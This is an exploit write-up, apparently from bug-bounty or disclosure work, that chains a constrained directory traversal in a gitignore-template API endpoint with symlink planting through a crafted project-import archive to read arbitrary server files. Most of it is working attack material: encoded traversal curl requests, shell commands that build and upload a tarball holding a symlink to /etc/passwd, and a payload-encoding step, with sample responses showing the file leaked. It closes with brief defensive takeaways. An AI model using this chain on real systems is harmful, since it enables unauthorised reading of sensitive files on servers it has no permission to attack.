# Constrained Directory Traversal + Import Symlink Persistence for Arbitrary File Read (LFI Chain)

## Overview

Two bugs, neither exploitable alone, chain into P2 LFI:

- **Bug 1:** Template endpoint traversal constrained to specific extension (`.gitignore`) — no sensitive files normally use that ext
- **Bug 2:** Project import extracts attacker archives leaving symlinks on FS after failure; error response discloses temp path

**Chain:** import plants symlink with allowed ext pointing at any target → error reveals on-disk path → traversal reads symlink through allowed-ext pathway.

**Severity:** P2 — arbitrary file read accessible to web server.

---

## Indicators of Vulnerability

- Template/asset lookup endpoint accepting user name + appending fixed ext (`/api/v4/templates/gitignores/:name` → reads `<name>.gitignore`)
- Traversal sequences in `:name` not fully stripped/canonicalized
- Archive/project import extracts attacker tarballs, doesn't strip symlinks before writing to temp
- Import failure error discloses full temp extraction path

---

## Stage 1 — Confirm Constrained Traversal

```bash
# %2e%2e%2f == ../  —  reads file one level up, .gitignore still appended
curl "https://target.example.com/api/v4/templates/gitignores/%2e%2e%2fScala%2ea"
# Expected: contents of a .gitignore file outside default directory
# Proves path traversal live but constrained to .gitignore extension
```

At this stage: no arbitrary read — no secrets in `.gitignore`-named files.

---

## Stage 2 — Plant Symlink via Crafted Import Archive

```
Archive structure:
project.bundle
project.json
uploads/
uploads/link.gitignore -> /etc/passwd   ← symlink with allowed extension
VERSION
```

```bash
mkdir -p archive/uploads
ln -s /etc/passwd archive/uploads/link.gitignore
tar czf import.tar.gz -C archive .

curl -s -X POST "https://target.example.com/api/v4/projects/import" \
  -H "PRIVATE-TOKEN: <your_token>" \
  -F "path=test-import" \
  -F "file=@import.tar.gz"
# Expected: HTTP 422 + error body:
# /var/opt/<app>/shared/tmp/project_exports/root/<project>/<hash>/uploads/link.gitignore -> /etc/passwd
```

Record disclosed path (esp. hash/random component) — **load-bearing for Stage 3**.

---

## Stage 3 — Read Target File via Traversal + Symlink

```bash
URL="https://target.example.com"
PAYLOAD=$(echo "../../../public/uploads/../shared/tmp/project_exports/root/test-import-<hash>/uploads/link" \
  | sed 's|\.|%2e|g' \
  | sed 's|\/|%2f|g')

curl "$URL/api/v4/templates/gitignores/$PAYLOAD%2ea"
# Expected: contents of /etc/passwd returned as template content
```

---

## Example Requests and Responses

**Stage 1:**
```
HTTP/1.1 200 OK
{"name":"Scala","content":"*.class\n*.log\n..."}
```

**Stage 2:**
```
HTTP/1.1 422 Unprocessable Entity
{"message": "Import failed: /var/opt/app/shared/tmp/project_exports/root/test-import-a3f9c1d2/uploads/link.gitignore -> /etc/passwd"}
```

**Stage 3:**
```
HTTP/1.1 200 OK
{"name":"link","content":"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:..."}
```

---

## Key Takeaways

- **Two weak bugs chain into critical.** Constrained traversal + symlink primitive = full LFI.
- **Path disclosure in errors = load-bearing.** Without temp path leaked in Stage 2, Stage 3 infeasible (random hash unguessable). Treat info disclosure as security issue even when minor.
- **Symlink extraction without sanitization = dangerous.** Any feature extracting attacker archives without stripping/refusing symlinks = symlink planting primitive.
- **Defense in depth:** strip/reject symlinks during extraction; canonicalize + validate path params; don't expose internal FS paths in errors.
